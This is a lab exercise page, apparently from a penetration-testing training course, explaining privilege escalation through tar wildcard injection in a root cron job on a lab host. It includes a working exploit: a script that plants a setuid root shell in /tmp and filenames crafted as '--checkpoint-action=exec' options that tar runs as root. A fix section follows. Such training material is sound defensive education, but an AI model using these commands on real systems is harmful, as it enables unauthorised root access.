# C02 · Station E — tar and a star · ★★★☆

> [[Chapter-02-Overview]] · Previous: [[C02-Station-D-Cron-PATH-Hijack]]
> Host: `target-cron` · folder: `/opt/data`

Root's job runs `tar` with `*` inside a folder you can write. The shell replaces `*` with every filename before `tar` starts. A filename that looks like an option becomes an option.

This is shell wildcard expansion. It is not the sudo `*.log` rule in Chapter 03. There, the `*` is only a permission pattern.

## Spot it

```bash
ls -ld /opt/data
grep tar /etc/cron.d/* /etc/crontab /opt/maint/* /usr/local/sbin/* 2>/dev/null
```

The directory is writable, and the command contains `tar` and `*`.

## Do it

```bash
cd /opt/data
cat > pwn.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
EOF
chmod +x pwn.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh pwn.sh'
```

Wait up to a minute, then `/tmp/rootbash -p`.

The `--` tells `touch` that the rest is a filename, not an option for `touch`.

## Why

The shell expands `*` into the list of names in `/opt/data`. `tar` then sees `--checkpoint-action=exec=sh pwn.sh` as its own option and runs `pwn.sh` as root.

## Fix

Do not run `tar *` in a directory a user can write. Pass an explicit file list, or use `--` so later names cannot be options. `chmod 755 /opt/data`.
